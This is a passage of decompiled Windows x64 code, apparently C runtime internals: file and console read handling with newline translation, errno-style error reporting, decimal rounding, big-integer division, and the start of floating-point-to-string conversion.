          DVar4 = GetLastError();
          FUN_14000f030(DVar4);
          return -1;
        }
        *(byte *)((&DAT_14004c520)[lVar12] + 0x3d + (ulonglong)(param_1 & 0x3f) * 0x48) =
             -(iVar7 != (int)pbVar8 - (int)param_2) & 2U |
             *(byte *)((&DAT_14004c520)[lVar12] + 0x3d + (ulonglong)(param_1 & 0x3f) * 0x48) & 0xfd;
        return iVar7 * 2;
      }
      return iVar7;
    }
    bVar1 = *pbVar9;
    if (bVar1 == 0x1a) {
      bVar1 = *(byte *)((&DAT_14004c520)[lVar12] + 0x38 + uVar11 * 0x48);
      if ((bVar1 & 0x40) != 0) {
        *pbVar8 = 0x1a;
        goto LAB_140017379;
      }
      *(byte *)((&DAT_14004c520)[lVar12] + 0x38 + uVar11 * 0x48) = bVar1 | 2;
      goto LAB_14001737c;
    }
    pbVar5 = pbVar9 + 1;
    if (bVar1 == 0xd) {
      if (param_2 + param_3 <= pbVar5) {
        local_res8[0] = '\0';
        local_res10[0] = 0;
        BVar3 = ReadFile(hFile,local_res8,1,local_res10,(LPOVERLAPPED)0x0);
        if ((BVar3 == 0) || (local_res10[0] == 0)) {
          *pbVar8 = 0xd;
        }
        else if ((*(byte *)((&DAT_14004c520)[lVar12] + 0x38 + uVar11 * 0x48) & 0x48) == 0) {
          if ((local_res8[0] == '\n') && (pbVar8 == param_2)) goto LAB_14001730a;
          FUN_140016f30(param_1,(LARGE_INTEGER)0xffffffffffffffff,1);
          if (local_res8[0] == '\n') goto LAB_14001737c;
          *pbVar8 = 0xd;
        }
        else if (local_res8[0] == '\n') {
LAB_14001730a:
          *pbVar8 = 10;
        }
        else {
          *pbVar8 = 0xd;
          *(char *)((&DAT_14004c520)[lVar12] + 0x3a + uVar11 * 0x48) = local_res8[0];
        }
LAB_140017379:
        pbVar8 = pbVar8 + 1;
        goto LAB_14001737c;
      }
      if (*pbVar5 != 10) goto LAB_1400172a9;
      pbVar5 = pbVar9 + 2;
      *pbVar8 = 10;
    }
    else {
LAB_1400172a9:
      *pbVar8 = bVar1;
    }
    pbVar8 = pbVar8 + 1;
    pbVar9 = pbVar5;
  } while( true );
}


// Function: FUN_140017540

int FUN_140017540(uint param_1,byte *param_2,uint param_3)

{
  bool bVar1;
  int iVar2;
  __acrt_ptd *p_Var3;
  
  if (param_1 == 0xfffffffe) {
    p_Var3 = FUN_14000f07c();
    *(undefined4 *)p_Var3 = 0;
    p_Var3 = FUN_14000f0a0();
    *(undefined4 *)p_Var3 = 9;
    return -1;
  }
  if (((int)param_1 < 0) || (DAT_14004c920 <= param_1)) {
    bVar1 = false;
  }
  else {
    bVar1 = true;
  }
  if (bVar1) {
    if ((*(byte *)((&DAT_14004c520)[(longlong)(int)param_1 >> 6] + 0x38 +
                  (ulonglong)(param_1 & 0x3f) * 0x48) & 1) != 0) {
      if (param_3 < 0x80000000) {
        FUN_140015a38(param_1);
        iVar2 = -1;
        if ((*(byte *)((&DAT_14004c520)[(longlong)(int)param_1 >> 6] + 0x38 +
                      (ulonglong)(param_1 & 0x3f) * 0x48) & 1) == 0) {
          p_Var3 = FUN_14000f0a0();
          *(undefined4 *)p_Var3 = 9;
          p_Var3 = FUN_14000f07c();
          *(undefined4 *)p_Var3 = 0;
        }
        else {
          iVar2 = FUN_140017660(param_1,param_2,param_3);
        }
        FUN_140015a60(param_1);
        return iVar2;
      }
      p_Var3 = FUN_14000f07c();
      *(undefined4 *)p_Var3 = 0;
      p_Var3 = FUN_14000f0a0();
      *(undefined4 *)p_Var3 = 0x16;
      goto LAB_1400175c6;
    }
  }
  p_Var3 = FUN_14000f07c();
  *(undefined4 *)p_Var3 = 0;
  p_Var3 = FUN_14000f0a0();
  *(undefined4 *)p_Var3 = 9;
LAB_1400175c6:
  FUN_14000eef8();
  return -1;
}


// Function: FUN_140017660

int FUN_140017660(uint param_1,byte *param_2,uint param_3)

{
  char cVar1;
  byte bVar2;
  BOOL BVar3;
  uint uVar4;
  __acrt_ptd *p_Var5;
  ulonglong uVar6;
  byte *pbVar7;
  undefined7 extraout_var;
  byte *pbVar8;
  short sVar9;
  uint nNumberOfBytesToRead;
  int iVar10;
  ulonglong uVar11;
  longlong lVar12;
  byte *pbVar13;
  DWORD local_res20 [2];
  DWORD local_68 [2];
  HANDLE local_60;
  ulonglong local_58;
  ulonglong local_50;
  byte *local_48;
  
  if (param_1 == 0xfffffffe) {
    p_Var5 = FUN_14000f07c();
    *(undefined4 *)p_Var5 = 0;
    p_Var5 = FUN_14000f0a0();
    *(undefined4 *)p_Var5 = 9;
    return -1;
  }
  pbVar7 = (byte *)0x0;
  iVar10 = 0;
  if ((-1 < (int)param_1) && (param_1 < DAT_14004c920)) {
    uVar6 = (ulonglong)(param_1 & 0x3f);
    local_50 = 1;
    local_58 = (ulonglong)(longlong)(int)param_1 >> 6;
    lVar12 = (&DAT_14004c520)[local_58];
    if ((*(byte *)(lVar12 + 0x38 + uVar6 * 0x48) & 1) != 0) {
      if (param_3 < 0x80000000) {
        if ((param_3 == 0) || ((*(byte *)(lVar12 + 0x38 + uVar6 * 0x48) & 2) != 0)) {
          return 0;
        }
        if (param_2 != (byte *)0x0) {
          local_60 = *(HANDLE *)(lVar12 + 0x28 + uVar6 * 0x48);
          cVar1 = *(char *)(lVar12 + 0x39 + uVar6 * 0x48);
          if (cVar1 == '\x01') {
            if ((~(byte)param_3 & 1) == 0) goto LAB_14001775a;
            uVar4 = param_3 >> 1;
            if (uVar4 < 4) {
              uVar4 = 4;
            }
            pbVar7 = _malloc_base((ulonglong)uVar4);
            FUN_14000f150((LPVOID)0x0);
            FUN_14000f150((LPVOID)0x0);
            if (pbVar7 != (byte *)0x0) {
              lVar12 = FUN_140016f30(param_1,(LARGE_INTEGER)0x0,1);
              *(longlong *)((&DAT_14004c520)[local_58] + 0x30 + uVar6 * 0x48) = lVar12;
              param_2 = pbVar7;
              goto LAB_1400177fc;
            }
            p_Var5 = FUN_14000f0a0();
            *(undefined4 *)p_Var5 = 0xc;
            p_Var5 = FUN_14000f07c();
            *(undefined4 *)p_Var5 = 8;
          }
          else {
            uVar4 = param_3;
            if ((cVar1 == '\x02') && ((~(byte)param_3 & 1) == 0)) {
LAB_14001775a:
              p_Var5 = FUN_14000f07c();
              *(undefined4 *)p_Var5 = 0;
              p_Var5 = FUN_14000f0a0();
              *(undefined4 *)p_Var5 = 0x16;
              FUN_14000eef8();
            }
            else {
LAB_1400177fc:
              pbVar13 = param_2;
              nNumberOfBytesToRead = uVar4;
              if (((*(byte *)((&DAT_14004c520)[local_58] + 0x38 + uVar6 * 0x48) & 0x48) != 0) &&
                 ((bVar2 = *(byte *)((&DAT_14004c520)[local_58] + 0x3a + uVar6 * 0x48), bVar2 != 10
                  && (uVar4 != 0)))) {
                *param_2 = bVar2;
                nNumberOfBytesToRead = uVar4 - 1;
                pbVar13 = param_2 + 1;
                iVar10 = 1;
                *(undefined1 *)((&DAT_14004c520)[local_58] + 0x3a + uVar6 * 0x48) = 10;
                if ((cVar1 != '\0') &&
                   ((bVar2 = *(byte *)((&DAT_14004c520)[local_58] + 0x3b + uVar6 * 0x48),
                    bVar2 != 10 && (nNumberOfBytesToRead != 0)))) {
                  *pbVar13 = bVar2;
                  pbVar13 = param_2 + 2;
                  nNumberOfBytesToRead = uVar4 - 2;
                  *(undefined1 *)((&DAT_14004c520)[local_58] + 0x3b + uVar6 * 0x48) = 10;
                  iVar10 = 2;
                  if ((cVar1 == '\x01') &&
                     ((bVar2 = *(byte *)((&DAT_14004c520)[local_58] + 0x3c + uVar6 * 0x48),
                      bVar2 != 10 && (iVar10 = 2, nNumberOfBytesToRead != 0)))) {
                    *pbVar13 = bVar2;
                    iVar10 = 3;
                    pbVar13 = param_2 + 3;
                    nNumberOfBytesToRead = uVar4 - 3;
                    *(undefined1 *)((&DAT_14004c520)[local_58] + 0x3c + uVar6 * 0x48) = 10;
                  }
                }
              }
              local_68[0] = 0;
              local_48 = param_2;
              bVar2 = FUN_140016c64(param_1);
              if ((((int)CONCAT71(extraout_var,bVar2) == 0) ||
                  (-1 < *(char *)((&DAT_14004c520)[local_58] + 0x38 + uVar6 * 0x48))) ||
                 (BVar3 = GetConsoleMode(local_60,local_68), BVar3 == 0)) {
                local_50 = local_50 & 0xffffffffffffff00;
LAB_140017932:
                local_res20[0] = 0;
                BVar3 = ReadFile(local_60,pbVar13,nNumberOfBytesToRead,local_res20,(LPOVERLAPPED)0x0
                                );
                if ((BVar3 != 0) && (uVar4 = local_res20[0], local_res20[0] <= param_3)) {
LAB_140017974:
                  iVar10 = iVar10 + uVar4;
                  if (*(char *)((&DAT_14004c520)[local_58] + 0x38 + uVar6 * 0x48) < '\0') {
                    if (cVar1 == '\x02') {
                      uVar11 = (ulonglong)(longlong)iVar10 >> 1;
                      if ((char)local_50 == '\0') {
                        iVar10 = FUN_140017014(param_1,(short *)local_48,uVar11);
                      }
                      else {
                        pbVar13 = local_48;
                        for (pbVar8 = local_48; pbVar8 < local_48 + uVar11 * 2;
                            pbVar8 = pbVar8 + lVar12) {
                          sVar9 = *(short *)pbVar8;
                          if (sVar9 == 0x1a) {
                            pbVar8 = (byte *)((&DAT_14004c520)[local_58] + 0x38 + uVar6 * 0x48);
                            *pbVar8 = *pbVar8 | 2;
                            break;
                          }
                          if (((sVar9 == 0xd) && (pbVar8 + 2 < local_48 + uVar11 * 2)) &&
                             (*(short *)(pbVar8 + 2) == 10)) {
                            sVar9 = 10;
                            lVar12 = 4;
                          }
                          else {
                            lVar12 = 2;
                          }
                          *(short *)pbVar13 = sVar9;
                          pbVar13 = pbVar13 + 2;
                        }
                        iVar10 = (int)((longlong)pbVar13 - (longlong)local_48 >> 1) * 2;
                      }
                    }
                    else {
                      iVar10 = FUN_140017210(param_1,pbVar13,(longlong)iVar10);
                    }
                  }
                  goto LAB_140017912;
                }
                uVar4 = GetLastError();
                if (uVar4 != 5) {
                  if (uVar4 == 0x6d) {
                    iVar10 = 0;
                    goto LAB_140017912;
                  }
                  goto LAB_140017908;
                }
                p_Var5 = FUN_14000f0a0();
                *(undefined4 *)p_Var5 = 9;
                p_Var5 = FUN_14000f07c();
                *(undefined4 *)p_Var5 = 5;
              }
              else {
                if (cVar1 != '\x02') goto LAB_140017932;
                local_res20[0] = 0;
                BVar3 = ReadConsoleW(local_60,pbVar13,nNumberOfBytesToRead >> 1,local_res20,
                                     (PCONSOLE_READCONSOLE_CONTROL)0x0);
                if (BVar3 != 0) {
                  uVar4 = local_res20[0] * 2;
                  goto LAB_140017974;
                }
                uVar4 = GetLastError();
LAB_140017908:
                FUN_14000f030(uVar4);
              }
            }
          }
          iVar10 = -1;
LAB_140017912:
          FUN_14000f150(pbVar7);
          return iVar10;
        }
      }
      p_Var5 = FUN_14000f07c();
      *(undefined4 *)p_Var5 = 0;
      p_Var5 = FUN_14000f0a0();
      *(undefined4 *)p_Var5 = 0x16;
      goto LAB_140017a9f;
    }
  }
  p_Var5 = FUN_14000f07c();
  *(undefined4 *)p_Var5 = 0;
  p_Var5 = FUN_14000f0a0();
  *(undefined4 *)p_Var5 = 9;
LAB_140017a9f:
  FUN_14000eef8();
  return -1;
}


// Function: FUN_140017ac0

bool FUN_140017ac0(char *param_1,char *param_2,int param_3,int param_4,int param_5)

{
  int iVar1;
  char *pcVar2;
  
  if (param_5 == 0) {
    return '4' < *param_2;
  }
  iVar1 = fegetround();
  if (iVar1 == 0) {
    if ('5' < *param_2) {
      return true;
    }
    if ('4' < *param_2) {
      pcVar2 = param_2;
      if (param_4 == 0) {
        return true;
      }
      do {
        pcVar2 = pcVar2 + 1;
      } while (*pcVar2 == '0');
      if (*pcVar2 != '\0') {
        return true;
      }
      if (param_2 != param_1) {
        return (bool)(param_2[-1] & 1);
      }
    }
  }
  else if (iVar1 == 0x200) {
    if (param_4 != 0) {
      for (; *param_2 == '0'; param_2 = param_2 + 1) {
      }
      if (*param_2 == '\0') {
        return false;
      }
    }
    if (param_3 != 0x2d) {
      return true;
    }
  }
  else if (iVar1 == 0x100) {
    if (param_4 != 0) {
      for (; *param_2 == '0'; param_2 = param_2 + 1) {
      }
      if (*param_2 == '\0') {
        return false;
      }
    }
    if (param_3 == 0x2d) {
      return true;
    }
  }
  return false;
}


// Function: FUN_140017b90

undefined4
FUN_140017b90(char *param_1,ulonglong param_2,int param_3,int *param_4,int param_5,int param_6,
             longlong *param_7)

{
  char *pcVar1;
  longlong lVar2;
  char cVar3;
  bool bVar4;
  int iVar5;
  char *pcVar6;
  undefined4 uVar7;
  char *pcVar8;
  longlong lVar9;
  
  if ((param_1 != (char *)0x0) && (param_2 != 0)) {
    *param_1 = '\0';
    iVar5 = 0;
    if (0 < param_3) {
      iVar5 = param_3;
    }
    if (param_2 <= (ulonglong)(longlong)(iVar5 + 1)) {
      uVar7 = 0x22;
      goto LAB_140017bb4;
    }
    if (param_4 != (int *)0x0) {
      pcVar1 = *(char **)(param_4 + 2);
      *param_1 = '0';
      pcVar6 = pcVar1;
      pcVar8 = param_1;
      while( true ) {
        pcVar8 = pcVar8 + 1;
        if (param_3 < 1) break;
        cVar3 = *pcVar6;
        if (cVar3 == '\0') {
          cVar3 = '0';
        }
        else {
          pcVar6 = pcVar6 + 1;
        }
        *pcVar8 = cVar3;
        param_3 = param_3 + -1;
      }
      *pcVar8 = '\0';
      if ((-1 < param_3) && (bVar4 = FUN_140017ac0(pcVar1,pcVar6,*param_4,param_5,param_6), bVar4))
      {
        while( true ) {
          pcVar8 = pcVar8 + -1;
          if (*pcVar8 != '9') break;
          *pcVar8 = '0';
        }
        *pcVar8 = *pcVar8 + '\x01';
      }
      if (*param_1 == '1') {
        param_4[1] = param_4[1] + 1;
      }
      else {
        lVar2 = -1;
        do {
          lVar9 = lVar2;
          lVar2 = lVar9 + 1;
        } while (param_1[lVar9 + 2] != '\0');
        FUN_14001d9c0((undefined8 *)param_1,(undefined8 *)(param_1 + 1),lVar9 + 2);
      }
      return 0;
    }
  }
  uVar7 = 0x16;
LAB_140017bb4:
  *(undefined4 *)((longlong)param_7 + 0x2c) = uVar7;
  *(undefined1 *)(param_7 + 6) = 1;
  FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,param_7);
  return uVar7;
}


// Function: FUN_140017ca0

ulonglong FUN_140017ca0(uint *param_1,uint *param_2)

{
  ulonglong uVar1;
  ulonglong uVar2;
  ulonglong uVar3;
  uint uVar4;
  uint *puVar5;
  uint uVar6;
  ulonglong uVar7;
  longlong lVar8;
  int iVar9;
  longlong lVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  ulonglong uVar16;
  ulonglong uVar17;
  uint uVar18;
  byte local_res8;
  uint local_res18;
  undefined8 local_238;
  ulonglong local_228;
  undefined1 local_214 [468];
  
  if ((*param_1 == 0) || (uVar4 = *param_2, uVar4 == 0)) {
    return 0;
  }
  uVar15 = *param_1 - 1;
  uVar16 = (ulonglong)uVar15;
  uVar14 = uVar4 - 1;
  if (uVar14 == 0) {
    uVar4 = param_2[1];
    uVar7 = 0;
    if (uVar4 == 1) {
      uVar4 = param_1[1];
      *param_1 = 0;
      memcpy_s(param_1 + 1,0x1cc,local_214,0);
      return (ulonglong)uVar4;
    }
    uVar17 = uVar7;
    if (uVar15 != 0) {
      while (uVar15 != 0xffffffff) {
        lVar8 = uVar16 + 1;
        uVar15 = (int)uVar16 - 1;
        uVar16 = (ulonglong)uVar15;
        uVar1 = (ulonglong)param_1[lVar8] | uVar7 << 0x20;
        uVar7 = uVar1 % (ulonglong)uVar4;
        uVar17 = (uVar17 << 0x20) + (uVar1 / uVar4 & 0xffffffff);
      }
      *param_1 = 0;
      memcpy_s(param_1 + 1,0x1cc,local_214,0);
      param_1[1] = (uint)uVar7;
      param_1[2] = 0;
      *param_1 = 1;
      return uVar17;
    }
    uVar14 = param_1[1];
    *param_1 = 0;
    memcpy_s(param_1 + 1,0x1cc,local_214,0);
    uVar15 = uVar14 % uVar4;
    param_1[1] = uVar15;
    *param_1 = (uint)(uVar15 != 0);
    return (ulonglong)uVar14 / (ulonglong)uVar4;
  }
  if (uVar15 < uVar14) {
    return 0;
  }
  lVar8 = (longlong)(int)uVar15;
  iVar11 = uVar15 - uVar14;
  lVar10 = (longlong)iVar11;
  if (lVar10 <= lVar8) {
    puVar5 = param_1 + lVar8 + 1;
    uVar13 = uVar15;
    do {
      if (*(uint *)((longlong)param_2 + (lVar10 * -4 - (longlong)param_1) + (longlong)puVar5) !=
          *puVar5) {
        if (param_1[(longlong)(int)uVar13 + 1] <= param_2[(longlong)(int)(uVar13 - iVar11) + 1])
        goto LAB_140017e2b;
        break;
      }
      uVar13 = uVar13 - 1;
      lVar8 = lVar8 + -1;
      puVar5 = puVar5 + -1;
    } while (lVar10 <= lVar8);
  }
  iVar11 = iVar11 + 1;
LAB_140017e2b:
  if (iVar11 == 0) {
    return 0;
  }
  uVar14 = param_2[(ulonglong)uVar14 + 1];
  local_res18 = param_2[(ulonglong)(uVar4 - 2) + 1];
  uVar13 = 0;
  uVar7 = 0;
  iVar9 = 0x1f;
  if (uVar14 != 0) {
    for (; uVar14 >> iVar9 == 0; iVar9 = iVar9 + -1) {
    }
  }
  if (uVar14 == 0) {
    iVar9 = 0x20;
    local_res8 = 0;
  }
  else {
    iVar9 = 0x1f - iVar9;
    local_res8 = 0x20 - (char)iVar9;
    if (iVar9 == 0) goto LAB_140017ec2;
  }
  uVar6 = local_res18 >> (local_res8 & 0x1f);
  local_res18 = local_res18 << ((byte)iVar9 & 0x1f);
  uVar14 = uVar6 | uVar14 << ((byte)iVar9 & 0x1f);
  if (2 < uVar4) {
    local_res18 = local_res18 | param_2[(ulonglong)(uVar4 - 3) + 1] >> (local_res8 & 0x1f);
  }
LAB_140017ec2:
  iVar11 = iVar11 + -1;
  local_228 = 0;
  uVar17 = uVar7;
  if (-1 < iVar11) {
    uVar1 = (ulonglong)uVar14;
    uVar14 = iVar11 + uVar4;
    do {
      uVar15 = uVar13;
      if (uVar14 <= (uint)uVar16) {
        uVar15 = param_1[(ulonglong)uVar14 + 1];
      }
      uVar6 = param_1[(ulonglong)(uVar14 - 2) + 1];
      uVar17 = (ulonglong)uVar6;
      local_238 = CONCAT44(uVar15,param_1[(ulonglong)(uVar14 - 1) + 1]);
      if (iVar9 != 0) {
        local_238 = (ulonglong)(uVar6 >> (local_res8 & 0x3f)) | local_238 << ((byte)iVar9 & 0x3f);
        uVar6 = uVar6 << ((byte)iVar9 & 0x1f);
        uVar17 = (ulonglong)uVar6;
        if (2 < uVar14) {
          uVar17 = (ulonglong)(uVar6 | param_1[(ulonglong)(uVar14 - 3) + 1] >> (local_res8 & 0x1f));
        }
      }
      uVar2 = local_238 / uVar1;
      local_238 = local_238 % uVar1;
      if (0xffffffff < uVar2) {
        lVar8 = uVar2 - 0xffffffff;
        uVar2 = 0xffffffff;
        local_238 = local_238 + lVar8 * uVar1;
      }
      if (local_238 < 0x100000000) {
        uVar3 = local_res18 * uVar2;
        do {
          if (uVar3 <= (local_238 << 0x20 | uVar17)) break;
          uVar2 = uVar2 - 1;
          uVar3 = uVar3 - local_res18;
          local_238 = local_238 + uVar1;
        } while (local_238 < 0x100000000);
      }
      if (uVar2 != 0) {
        uVar16 = uVar7;
        uVar6 = uVar13;
        puVar5 = param_2;
        if (uVar4 != 0) {
          do {
            uVar16 = uVar16 + puVar5[1] * uVar2;
            uVar17 = uVar16 >> 0x20;
            uVar12 = (uint)uVar16;
            uVar16 = uVar17 + 1;
            if (uVar12 <= param_1[(ulonglong)(uVar6 + iVar11) + 1]) {
              uVar16 = uVar17;
            }
            uVar18 = uVar6 + 1;
            param_1[(ulonglong)(uVar6 + iVar11) + 1] =
                 param_1[(ulonglong)(uVar6 + iVar11) + 1] - uVar12;
            uVar6 = uVar18;
            puVar5 = puVar5 + 1;
          } while (uVar18 < uVar4);
        }
        if (uVar15 < uVar16) {
          uVar16 = uVar7;
          uVar15 = uVar13;
          puVar5 = param_2;
          if (uVar4 != 0) {
            do {
              uVar6 = uVar15 + 1;
              uVar16 = uVar16 + param_1[(ulonglong)(uVar15 + iVar11) + 1] + (ulonglong)puVar5[1];
              param_1[(ulonglong)(uVar15 + iVar11) + 1] = (uint)uVar16;
              uVar16 = uVar16 >> 0x20;
              uVar15 = uVar6;
              puVar5 = puVar5 + 1;
            } while (uVar6 < uVar4);
          }
          uVar2 = uVar2 - 1;
        }
        uVar16 = (ulonglong)(uVar14 - 1);
      }
      uVar15 = (uint)uVar16;
      uVar14 = uVar14 - 1;
      uVar17 = (local_228 << 0x20) + (uVar2 & 0xffffffff);
      iVar11 = iVar11 + -1;
      local_228 = uVar17;
    } while (-1 < iVar11);
  }
  uVar15 = uVar15 + 1;
  uVar4 = uVar15;
  if (uVar15 < *param_1) {
    do {
      uVar16 = (ulonglong)uVar4;
      uVar4 = uVar4 + 1;
      param_1[uVar16 + 1] = 0;
    } while (uVar4 < *param_1);
  }
  *param_1 = uVar15;
  while( true ) {
    if (uVar15 == 0) {
      return uVar17;
    }
    uVar15 = uVar15 - 1;
    if (param_1[(ulonglong)uVar15 + 1] != 0) break;
    *param_1 = uVar15;
  }
  return uVar17;
}


// Function: FUN_14001812c

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

undefined8
FUN_14001812c(ulonglong param_1,int param_2,uint param_3,undefined4 *param_4,char *param_5,
             longlong param_6)

{
  uint *puVar1;
  byte bVar2;
  sbyte sVar3;
  undefined4 uVar4;
  uint uVar5;
  ulonglong uVar6;
  undefined8 uVar7;
  __acrt_ptd *p_Var8;
  longlong lVar9;
  byte bVar10;
  char cVar11;
  int iVar12;
  uint uVar13;
  ulonglong uVar14;
  ulonglong uVar15;
  uint uVar16;
  char *pcVar17;
  uint uVar18;
  uint uVar19;
  int iVar20;
  char *pcVar21;
  ulonglong uVar22;
  uint uVar23;
  rsize_t _MaxCount;
  uint uVar24;
  uint uVar25;
  undefined8 uVar26;
  bool bVar27;
  double dVar28;
  undefined1 auStackY_828 [32];
  uint local_7f0;
  uint local_7ec;
  undefined8 local_7e8;
  uint local_7e0;
  uint local_7dc;
  uint local_7d8 [2];
  uint local_7d0;
  uint local_7cc;
  uint *local_7c8;
  byte local_7c0 [8];
  char local_7b8;
  uint *local_7b0;
  char *local_7a8;
  undefined4 *local_7a0;
  uint local_798;
  undefined8 local_794;
  uint local_5c8;
  uint local_5c4 [115];
  uint local_3f8;
  uint local_3f4 [115];
  uint local_228;
  uint local_224 [115];
  ulonglong local_58;
  
  local_58 = DAT_14004b040 ^ (ulonglong)auStackY_828;
  local_7a8 = param_5;
  local_7dc = param_3;
  local_7a0 = param_4;
  FUN_14001b570((uint *)local_7c0);
  uVar26 = 1;
  local_7b8 = (local_7c0[0] & 0x1f) != 0x1f;
  if ((bool)local_7b8) {
    FUN_14001b600((ulonglong *)local_7c0);
  }
  *(char **)(param_4 + 2) = param_5;
  uVar4 = 0x20;
  if ((longlong)param_1 < 0) {
    uVar4 = 0x2d;
  }
  local_7d8[0] = 0;
  *param_4 = uVar4;
  FUN_14001b500(local_7d8,0,0);
  uVar6 = param_1 >> 0x34 & 0x7ff;
  if (uVar6 == 0) {
    if (((param_1 & 0xfffffffffffff) != 0) && ((local_7d8[0] & 0x1000000) == 0)) {
LAB_1400182ce:
      local_7ec = 0;
      local_7cc = 0x8001f;
      FUN_14001b500(&local_7d0,0,0);
      FUN_14001b500(&local_7ec,0x8001f,local_7cc);
      local_7ec = param_2 + 1;
      uVar22 = (param_1 & 0x7fffffffffffffff) >> 0x34;
      uVar6 = (-(ulonglong)(uVar22 != 0) & 0x10000000000000) + (param_1 & 0xfffffffffffff);
      uVar25 = (2 - (uint)(uVar22 != 0)) + (uint)((param_1 & 0x7fffffffffffffff) >> 0x34);
      FUN_14001b730();
      dVar28 = FUN_14001b660();
      uVar5 = -(uint)(((int)dVar28 + 0x80000001U & 0xfffffffe) != 0) & (int)dVar28;
      uVar18 = (uint)(uVar6 >> 0x20);
      local_794 = uVar6;
      uVar23 = (uint)(uVar18 != 0);
      uVar16 = uVar23 + 1;
      if (uVar25 < 0x434) {
        if (uVar25 == 0x36) {
LAB_140018764:
          local_7e8 = (uint *)((ulonglong)local_7e8._4_4_ << 0x20);
          puVar1 = (uint *)((longlong)&local_794 + (ulonglong)(-(uint)(uVar18 != 0) & 4));
          iVar12 = 0x1f;
          bVar27 = *puVar1 == 0;
          if (!bVar27) {
            for (; *puVar1 >> iVar12 == 0; iVar12 = iVar12 + -1) {
            }
          }
          if (bVar27) {
            iVar12 = 0;
          }
          else {
            iVar12 = iVar12 + 1;
          }
          uVar23 = (iVar12 == 0x20) + uVar16;
          if (uVar23 < 0x74) {
            uVar18 = uVar23 - 1;
            while (uVar18 != 0xffffffff) {
              uVar24 = uVar18 - 1;
              if (uVar18 < uVar16) {
                iVar12 = *(int *)((longlong)&local_794 + (ulonglong)uVar18 * 4);
              }
              else {
                iVar12 = 0;
              }
              if (uVar24 < uVar16) {
                uVar13 = *(uint *)((longlong)&local_794 + (ulonglong)uVar24 * 4);
              }
              else {
                uVar13 = 0;
              }
              *(uint *)((longlong)&local_794 + (ulonglong)uVar18 * 4) = uVar13 >> 0x1f | iVar12 * 2;
              uVar18 = uVar24;
            }
          }
          else {
            uVar23 = 0;
          }
          uVar16 = 0x435 - uVar25 >> 5;
          local_798 = uVar23;
          FUN_14001d600((undefined1 (*) [32])local_3f4,0,(ulonglong)uVar16 * 4);
          local_3f4[uVar16] = 1 << ((byte)(0x435 - uVar25) & 0x1f);
        }
        else {
          local_3f4[1] = 0x100000;
          local_3f4[0] = 0;
          local_3f8 = 2;
          if (uVar18 == 0) goto LAB_140018764;
          uVar6 = 0;
          do {
            if (local_3f4[uVar6] != *(uint *)((longlong)&local_794 + uVar6 * 4)) goto LAB_140018764;
            uVar23 = (int)uVar6 + 1;
            uVar6 = (ulonglong)uVar23;
          } while (uVar23 != 2);
          local_7e8 = (uint *)((ulonglong)local_7e8._4_4_ << 0x20);
          iVar12 = 0x1f;
          if (uVar18 != 0) {
            for (; uVar18 >> iVar12 == 0; iVar12 = iVar12 + -1) {
            }
          }
          if (uVar18 == 0) {
            iVar12 = 0;
          }
          else {
            iVar12 = iVar12 + 1;
          }
          local_798 = (0x20U - iVar12 < 2) + uVar16;
          if (local_798 < 0x74) {
            uVar23 = local_798 - 1;
            while (uVar23 != 0xffffffff) {
              uVar18 = uVar23 - 1;
              if (uVar23 < uVar16) {
                iVar12 = *(int *)((longlong)&local_794 + (ulonglong)uVar23 * 4);
              }
              else {
                iVar12 = 0;
              }
              if (uVar18 < uVar16) {
                uVar24 = *(uint *)((longlong)&local_794 + (ulonglong)uVar18 * 4);
              }
              else {
                uVar24 = 0;
              }
              *(uint *)((longlong)&local_794 + (ulonglong)uVar23 * 4) = uVar24 >> 0x1e | iVar12 * 4;
              uVar23 = uVar18;
            }
          }
          else {
            local_3f8 = 0;
            local_798 = 0;
            memcpy_s(&local_794,0x1cc,local_3f4,0);
          }
          uVar23 = local_798;
          uVar16 = 0x436 - uVar25 >> 5;
          FUN_14001d600((undefined1 (*) [32])local_3f4,0,(ulonglong)uVar16 * 4);
          local_3f4[uVar16] = 1 << ((byte)(0x436 - uVar25) & 0x1f);
        }
        local_3f8 = uVar16 + 1;
        _MaxCount = (ulonglong)local_3f8 << 2;
      }
      else {
        local_3f4[1] = 0x100000;
        local_3f4[0] = 0;
        local_3f8 = 2;
        if (uVar18 == 0) {
LAB_140018525:
          local_7e8 = (uint *)((ulonglong)local_7e8._4_4_ << 0x20);
          uVar24 = uVar25 - 0x433 & 0x1f;
          uVar18 = uVar25 - 0x433 >> 5;
          sVar3 = (sbyte)uVar24;
          bVar10 = 0x20 - sVar3;
          uVar25 = (int)(1L << (bVar10 & 0x3f)) - 1;
          puVar1 = (uint *)((longlong)&local_794 + (ulonglong)uVar23 * 4);
          iVar12 = 0x1f;
          bVar27 = *puVar1 == 0;
          if (!bVar27) {
            for (; *puVar1 >> iVar12 == 0; iVar12 = iVar12 + -1) {
            }
          }
          if (bVar27) {
            iVar12 = 0;
          }
          else {
            iVar12 = iVar12 + 1;
          }
          if ((uVar16 + uVar18 < 0x74) &&
             (local_798 = (0x20U - iVar12 < uVar24) + uVar16 + uVar18, local_798 < 0x74)) {
            uVar23 = local_798;
            while (uVar23 = uVar23 - 1, uVar23 != uVar18 - 1) {
              uVar24 = uVar23 - uVar18;
              if (uVar24 < uVar16) {
                uVar13 = *(uint *)((longlong)&local_794 + (ulonglong)uVar24 * 4);
              }
              else {
                uVar13 = 0;
              }
              if (uVar24 - 1 < uVar16) {
                uVar24 = *(uint *)((longlong)&local_794 + (ulonglong)(uVar24 - 1) * 4);
              }
              else {
                uVar24 = 0;
              }
              *(uint *)((longlong)&local_794 + (ulonglong)uVar23 * 4) =
                   (uVar24 & ~uVar25) >> (bVar10 & 0x1f) | (uVar13 & uVar25) << sVar3;
            }
            uVar6 = 0;
            if (uVar18 != 0) {
              do {
                *(undefined4 *)((longlong)&local_794 + uVar6 * 4) = 0;
                uVar23 = (int)uVar6 + 1;
                uVar6 = (ulonglong)uVar23;
              } while (uVar23 != uVar18);
            }
          }
          else {
            local_3f8 = 0;
            local_798 = 0;
            memcpy_s(&local_794,0x1cc,local_3f4,0);
          }
          local_3f4[0] = 2;
        }
        else {
          uVar6 = 0;
          do {
            if (local_3f4[uVar6] != *(uint *)((longlong)&local_794 + uVar6 * 4)) goto LAB_140018525;
            uVar18 = (int)uVar6 + 1;
            uVar6 = (ulonglong)uVar18;
          } while (uVar18 != 2);
          local_7e8 = (uint *)((ulonglong)local_7e8._4_4_ << 0x20);
